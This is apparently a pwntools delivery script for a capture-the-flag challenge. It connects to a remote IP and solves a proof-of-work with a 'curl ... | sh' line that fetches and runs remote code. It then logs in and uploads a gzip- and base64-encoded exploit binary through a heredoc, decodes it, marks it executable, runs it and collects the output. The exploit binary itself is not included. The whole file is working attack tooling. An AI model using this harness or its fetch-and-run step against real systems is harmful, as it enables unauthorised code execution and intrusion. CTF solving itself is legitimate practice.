#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

with open("exp2", "rb") as f:
    data = f.read()

compressed = gzip.compress(data, 9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Size: {len(data)} -> {len(encoded)} b64")

io = remote(HOST, PORT)

io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
io.sendline(solution.encode())

log.info("Waiting for boot...")
io.recvuntil(b"login: ", timeout=180)
log.info("Got login")

io.sendline(b"ctf")
sleep(2)
io.recvuntil(b"$ ", timeout=30)

io.sendline(b"cd /tmp")
io.recvuntil(b"$ ", timeout=10)

log.info("Transferring...")
io.sendline(b"cat > /tmp/e.b64 << 'ENDDATA'")
sleep(0.2)

for i in range(0, len(encoded), 60):
    io.sendline(encoded[i:i+60].encode())
    sleep(0.01)

io.sendline(b"ENDDATA")
io.recvuntil(b"$ ", timeout=60)

io.sendline(b"base64 -d /tmp/e.b64 | gunzip > /tmp/e && chmod +x /tmp/e")
io.recvuntil(b"$ ", timeout=30)

io.sendline(b"ls -la /tmp/e")
io.recvuntil(b"$ ", timeout=10)

log.info("Running exploit...")
io.sendline(b"/tmp/e")

# Collect output with timeout
output = b""
start = time.time()
while time.time() - start < 120:
    try:
        chunk = io.recv(4096, timeout=5)
        output += chunk
        # Check for shell prompt or end
        if b"$ " in output[-100:]:
            break
    except:
        break

print("\n" + "="*60)
print("OUTPUT:")
print("="*60)
print(output.decode(errors='ignore'))
print("="*60)

io.close()
